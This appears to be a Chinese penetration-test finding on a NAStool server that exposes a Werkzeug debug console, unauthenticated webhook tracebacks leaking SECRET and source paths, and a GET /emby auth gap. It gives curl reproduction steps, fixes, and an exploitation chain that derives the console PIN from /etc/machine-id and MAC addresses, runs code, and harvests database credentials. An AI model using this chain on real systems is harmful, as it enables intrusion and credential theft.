# NAStool 高位端口上的暴露面三合一：/console 交互式控制台 + webhook 未捕获异常吐 traceback + GET /emby 方法级鉴权缺失

## 一、这个洞是什么

NAStool 以 `debug=True` 运行 Flask（Werkzeug 2.3.7 / Python 3.10.16），把两类调试产物一起暴露在业务鉴权之外；同一批 webhook 路由还存在方法级鉴权缺失。

**面 A — `/console` 交互式调试控制台**（finding 2558）

- 页面标题 `Console // Werkzeug Debugger`，带「Console Locked」PIN 表单；
- 前端脚本声明 `CONSOLE_MODE = true`、`EVALEX = true`、`EVALEX_TRUSTED = false`；
- **`SECRET` 明文回显**（Werkzeug 用来派生/校验 PIN 的密钥）。

**面 B — webhook 路由未捕获异常吐交互式 traceback**（finding 2595）

- `POST /plex`、`POST /emby` **无鉴权**：`@require_auth(focmd validation=False)` + `check_apikey` 关闭 ⇒ 直接进业务分支；
- 缺参即抛 `TypeError`（`json.loads()` 收到 dict），Werkzeug 返回**交互式 traceback 页**（约 24.9KB / 24.86KB）；
- 页面内联**真实应用源码片段 + 部署绝对路径**（`/volume1/@appstore/NAStool/nas-tools/web/main.py` 行号、`web/security.py`），并同样带 `EVALEX = true` 与 `SECRET`。

**面 C — GET 方法级鉴权缺失 + legacy GET 面全量证否**（finding 2686，本轮新增）

- `GET /emby` 零凭据返回 `200` + 2 字节 `Ok`（xxd `4f6b`）：请求越过了全部鉴权装饰器进入 `emby_webhook`，并拿到业务成功体；
- 同组 `GET /plex`、`/jellyfin`、`/telegram`、`/synology`、`/slack`、`/subscribe`、`/do`、`/backup`、`/upload`、`/dirlist` 全部 `405 / 153B + Allow: POST, OPTIONS` —— 这是 **Flask 原生 405（路由已注册、GET 方法未挂处理器）**，不是「鉴权拒绝」，不能据此认为已加固；
- 20 发零凭据 GET 矩阵确认：`/wechat`、`/synology`、`/subscribe`、`/do`、`/backup`、`/upload`、`/dirlist`、`/index`、`/basic`、`/users`、`/service` 均无数据回显；`/config/config.yaml` 为主题化 404；全量 body 对 `api_key|apikey|token|SECRET|/volume1|/var/packages|Traceback|Werkzeug Debugger` **0 命中**。

`EVALEX=true` 的含义：一旦输入正确 PIN（面 A）或通过页面上的 `__debugger__` 交互通道，即可在**应用进程上下文**执行任意 Python 表达式。

**判据边界（不要夸大）**：PIN 未解锁时只是高危暴露面 + 密钥/源码泄露，**不等于已命令执行**。Werkzeug PIN 由 `machine-id` + 网卡 MAC + 运行用户名 + `modname` + `app.__name__` 派生；面 B 泄露的绝对路径与源码片段是**推导 public_bits 的素材**（`app.__name__`、`modname`、用户名往往能从源码/路径推出），但 machine-id 与 MAC 仍需另一条本地信息泄露。不要对 `/console` 做 PIN 字典强度验证（9 位数字 + 固定延时，不可行且属高危动作）。

面 C 同理：只证明了「鉴权门缺失 + 方法可直达业务函数」，**没有**任何配置/凭据回显，按方法级鉴权一致性缺口定低危，不能包装成数据泄露。

## 二、前置条件

1. 目标端口公网可达（本例 HTTP 明文高位端口 3003）；
2. 零 Cookie / 零 Token / 零账号；
3. **curl 必须 `--noproxy '*'` 直连**。本机/平台若设了 `HTTP_PROXY`（mitmproxy 等），对高位端口 CONNECT 会 502 或被改写 → 典型假阴性；
4. 面 B 需 `Accept: text/html`（否则可能拿到 JSON 错误而非 HTML traceback 页）；
5. 全程只需 GET / POST 缺参请求，不需要任何写操作；
6. 面 C 观察 `Server: Werkzeug/2.3.7 Python/3.10.16` 可确认真实源站，避免把前置反代/SPA 兜底页当结论。

## 三、复现步骤与判据

### 步骤 1（面 A 主判据）：`GET /console`

```bash
H=http://<IP>:<PORT>
curl -sS --noproxy '*' -D console.hdr -o console.html "$H/console"
```

期望：

```
HTTP/1.1 200 OK
Server: Werkzeug/2.3.7 Python/3.10.16
Content-Type: text/html; charset=utf-8
Content-Length: 1563
Connection: close
```

```html
<title>Console // Werkzeug Debugger</title>
<script>
  var CONSOLE_MODE = true,
      EVALEX = true,
      EVALEX_TRUSTED = false,
      SECRET = "<32位随机串>";
</script>
<h1>Interactive Console</h1>
<h3>Console Locked</h3>
PIN: <input type=text name=pin size=14>
```

```bash
grep -oE 'CONSOLE_MODE = [a-z]+|EVALEX = [a-z]+|EVALEX_TRUSTED = [a-z]+|SECRET = "[^"]*"|Console Locked' console.html
```

### 步骤 2（面 A 旁证）：证明 debugger 中间件挂在应用根部，不是遗留路由

```bash
curl -sS --noproxy '*' -D - -o style.css \
  "$H/?__debugger__=yes&cmd=resource&f=style.css"
```

期望 `200`、`Content-Type: text/css`、`Content-Length: 6078`、`Content-Disposition: inline; filename=style.css`，正文为 debugger 样式原文。意义：`__debugger__` 在根路径 `/` 上也生效 ⇒ 中间件包裹整个 WSGI 应用。

### 步骤 3（面 B 主判据）：webhook 缺参触发 traceback

```bash
# ① /plex —— 3 字节表单体即可，无需任何 Cookie
curl -sS --noproxy '*' -X POST "$H/plex" \
  -H 'Accept: text/html' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'x=1' -D plex.hdr -o plex.html

# ② /emby —— 第二个独立入口，排除单路由偶发
curl -sS --noproxy '*' -X POST "$H/emby" \
  -H 'Accept: text/html' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'x=1' -D emby.hdr -o emby.html
```

命中形态：

```
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/2.3.7 Python/3.10.16
Content-Type: text/html; charset=utf-8
Content-Length: 24922     # /emby 为 24859
```

body 关键片段（逐字）：

```
<h1>TypeError</h1>
TypeError: the JSON object must be str, bytes or bytearray, not dict
EVALEX = true; SECRET = "<32位随机串>"
File "/volume1/@appstore/NAStool/nas-tools/web/main.py", line 1353, in plex_webhook
    @require_auth(focmd validation=False)
    request_json = json.loads(request.form.get('payload', {}))
File "/volume1/@appstore/NAStool/nas-tools/web/security.py", line 33, in wrapper
    if not focmd validation and not Config().get_config("security").get("check_apikey"):
        return func(*args, **kwargs)
```

`/emby` 对应 `main.py` line 1397 `emby_webhook` / `json.loads(request.form.get('data', {}))`。

页面其余帧还会带出依赖的绝对路径：`/var/packages/NAStool/target/lib/python3.10/site-packages/{flask/app.py, werkzeug/middleware/proxy_fix.py, flask_restx/api.py, flask/json/__init__.py}`、`/var/packages/python310/target/lib/python3.10/json/__init__.py`。

**为什么这两发就构成"无鉴权"**：traceback 帧里直接内联了 `@require_auth(focmd validation=False)` 与 `security.py` 的 wrapper 源码 —— 它自己承认"当 `check_apikey` 关闭时 `return func(*args, **kwargs)`"，即鉴权装饰器被配置短路。请求已越过 `require_auth` 与 `check_mediaserver_ip` 两道检查进入 `json.loads`。

### 步骤 4（旁证）：同组 webhook 路由同样免鉴权

```bash
# /jellyfin 合法请求 → 200 / 2B "Ok"（证明 media_server_webhook_allow_ip 默认 0.0.0.0/0，公网源 IP 已越过 check_mediaserver_ip）
curl -sS --noproxy '*' -X POST "$H/jellyfin" -H 'Content-Type: application/json' \
  --data-binary '{"NotificationType":"UserDataSaved","Name":"probe-98114"}'
# /telegram、/synology → 405 + Allow: POST, OPTIONS（Flask 原生 405，非 404/登录页 ⇒ 路由已注册且未挂鉴权装饰）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/telegram"
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/synology"
# /wechat → 200 / 31B "NAStool没有启用微信交互"（路由存在、功能关闭）
```

### 步骤 5（阴性对照，排除"全站异常页"误判）

```bash
# 业务层错误应被应用自己捕获，返回标准 JSON 而非 traceback
curl -sS --noproxy '*' -X POST "$H/api/v1/user/login" \
  -H 'Content-Type: multipart/form-data; boundary=' \
  --data-binary $'--\r\nContent-Disposition: form-data; name="username"\r\n\r\nadmin\r\n--\r\n'
# 期望 400 + {"errors":{"username":"用户名 Missing required parameter in the post body"},"message":"Input payload validation failed"}（约 161B），无 traceback
curl -sS --noproxy '*' "$H/api/v1/site/sites?apikey[]=x"
# 期望 200/133B {"code":401,"success":false,"message":"安全认证未通过，请检查ApiKey"}
```

再补一条：`GET /robots.txt` → 200 / 26B `User-agent: *` + `Disallow: /`（Flask 静态路由与源码一致，证明服务正常应答而非全站崩溃）。

### 步骤 6（面 C 主判据）：GET /emby 零凭据 200「Ok」

```bash
H=http://<IP>:<PORT>
# 6.1 核心一发：GET 直达业务函数并返回成功体
curl -sS --noproxy '*' -D - "$H/emby" | head -20
# 期望：
#   HTTP/1.1 200 OK
#   Server: Werkzeug/2.3.7 Python/3.10.16
#   Content-Type: text/html; charset=utf-8
#   Content-Length: 2
#   （空行）
#   Ok
curl -sS --noproxy '*' "$H/emby" | xxd | head -1        # 期望 00000000: 4f6b  Ok

# 6.2 对照组：证明「405 不是鉴权结论」
for p in plex jellyfin telegram synology slack subscribe do backup upload dirlist; do
  printf '%-10s ' "$p"
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/$p"
done
# 期望全部 405 / 153B；curl -sS --noproxy '*' -D - "$H/plex" | grep -i '^Allow'
#   ⇒ Allow: POST, OPTIONS（Flask 原生「方法未注册」）

# 6.3 证否矩阵：其余 GET 面是否有配置/凭据回显
for p in wechat subscribe do backup upload dirlist index basic users service config/config.yaml; do
  printf '%-20s ' "$p"
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/$p"
done
# 期望：/wechat 200/31B「NAStool没有启用微信交互」；/index /basic /users /service 302/217~221B
#       Location: /?next=%2F...（flask-login 未登录跳转，无数据）；/config/config.yaml 404/9449B 主题化 404
# 6.4 全量 body 扫描：任一发落盘后统一 grep
curl -sS --noproxy '*' -o all_get.txt "$H/" ; # 逐路径追加
grep -ilE 'api_key|apikey|token|SECRET|/volume1|/var/packages|Traceback|Werkzeug Debugger' all_get.txt
# 期望 0 命中
```

**源码侧证**（v2.9.1 `web/main.py`，58 条 `@App.route`）：

| 装饰器 | 条数 |
|---|---|
| `@login_required` | 47 |
| `@action_login_check`（/do） | 1 |
| `@require_auth`（/subscribe） | 1 |
| **无装饰器** | **9**（`/`、`/robots.txt`、`/wechat`、`/plex`、`/jellyfin`、`/emby`、`/telegram`、`/synology`、`/slack`） |

`app/helper/security_helper.py::allow_access` 在 `allow_ips` 为空时 `return True`；`check_mediaserver_ip` 在 `media_server_webhook_allow_ip` 为空时同样直接放行（等价 0.0.0.0/0）；`web/security.py::require_auth` 依赖 `config security.api_key`，`check_apikey=false` 时直接 `return func(*args, **kwargs)`。

## 四、判定成立的条件

**面 A**（三条同时满足）：
1. `GET /console` 200 且 body 含 `Console // Werkzeug Debugger` + `EVALEX = true`；
2. `?__debugger__=yes&cmd=resource&f=style.css` 在根路径返回 200/6078B 的 debugger 资源；
3. 阴性对照返回标准业务错误，不吐 traceback。

**面 B**（两条同时满足）：
1. `POST /plex` 或 `/emby` 缺参 → 500 且 body 含 `<h1>TypeError</h1>` + `__debugger__` + 应用源码帧（真实绝对路径 + 行号）；
2. 同应用内合法请求（如 `/jellyfin`）返回 200 正常业务响应 ⇒ 排除"全站异常页兜底"。

**面 C**（三条同时满足）：
1. `GET /emby` → 200 / 2B，body 逐字节 `Ok`；
2. 同组 `GET /plex` → 405 / 153B + `Allow: POST, OPTIONS`（证明是方法未注册，而非 404 路由不存在，也非 401/302 鉴权拦截）；
3. 全量 GET 面 grep 对凭据/路径关键词 0 命中 ⇒ 本条只定「方法级鉴权缺失」，不定数据泄露。

## 五、失败时的常见原因（按命中概率排序）

| 现象 | 原因 |
|---|---|
| 全路径 502 / curl code=000 | 漏了 `--noproxy '*'`，本机 mitm 代理对高位端口 CONNECT 失败（**最常见假阴性**） |
| `/console` 404 或返回业务登录页 | 调试器未启用，或 `/console` 被前置反代/ACL 拦截；换 `/?__debugger__=yes&cmd=resource&f=style.css` 判断中间件是否真在 |
| webhook 返回 200/JSON 而非 500 traceback | 带了合法 payload 或正确 Content-Type 被正常处理；必须**缺参**且 `Accept: text/html` |
| webhook 返回 401/403 | `check_apikey` 已开启或 `require_auth` 配置不同；此时面 B 不成立，面 A 另判 |
| 200 但 body 是 SPA 兜底页 | 站点对未知路径统一回 index；必须同时校验 `Content-Length`、`title`、`EVALEX` |
| 页面无 `SECRET` 字段 | Werkzeug 3.x 页面结构不同，或已加固；记录版本号另判 |
| 响应头显示 nginx/CDN 而非 Werkzeug | 打到前置层而非源站，需先定位源站或换端口 |
| `GET /emby` 回 302 到登录页 | 该实例 `check_apikey`/`login_required` 生效，或打的不是 NAStool 而是同名反代；用 `Server: Werkzeug` 头与 `/console` 交叉确认 |
| `GET /emby` 回 405 | 该版本 `/emby` 只挂 POST（新旧版本路由表不同）；此时按面 B 走 POST，不要据此判「无鉴权」 |
| `GET /xxx` 回 405 就以为安全 | 405 = Flask 方法未注册，**与鉴权无关**；换 POST 面重测 |

## 六、后续利用路径（按顺序，勿跳步）

1. **先补齐 PIN 五要素**：面 B 已给出 `app.__name__`/`modname`/模块路径/部署绝对路径（常含运行用户名语义）；再找任一本地信息泄露面（任意文件读、`/proc/self/mountinfo`、`/etc/machine-id`、`/sys/class/net/*/address`）即可离线推导 PIN（Werkzeug 官方算法），回 `/console` 解锁；
2. 解锁后第一发只做**只读证明**：`__import__('os').getcwd()`、`open('/etc/machine-id').read()`，落盘回显即止；
3. 只有在授权范围内才继续读 `config`/环境变量拿数据库连接串，进入横向；**严禁**在非预期/未确认范围时执行写文件、反弹 shell、改配置。
4. 面 C 的实战价值：`GET /emby` 是**无副作用的存活/产品指纹**（1 发即确认 NAStool + 版本），适合在资产测绘阶段替代重扫描。

## 七、修复建议（给防守方）

- 生产环境关闭 `debug=True`（`flask run --debug` / `run_simple(use_debugger=True)` 一律禁用）；
- 调试器只监听回环并置于 VPN/堡垒机之后；
- webhook 路由补齐鉴权（`require_auth` 应真实生效、`check_apikey` 默认开启），并**按方法**校验（GET/POST 都不能裸奔），对 `request.form.get()` 返回值做类型校验（不要直接喂给 `json.loads`）；
- `media_server_webhook_allow_ip` 不要留空（留空 = 全网放行）；
- 若曾暴露：轮换该应用所有密钥（`SECRET` 已泄露），排查是否被解锁过。

## 八、关联条目

- 同主机 `AFP/Netatalk 匿名 UAM`（:56048，`netatalk-afp-no-user-authent-anon-uam-zero-cred-volume-read`）是**不同协议/不同端口/不同根因**，非重复；其可读卷是补齐 PIN public_bits 的候选数据源。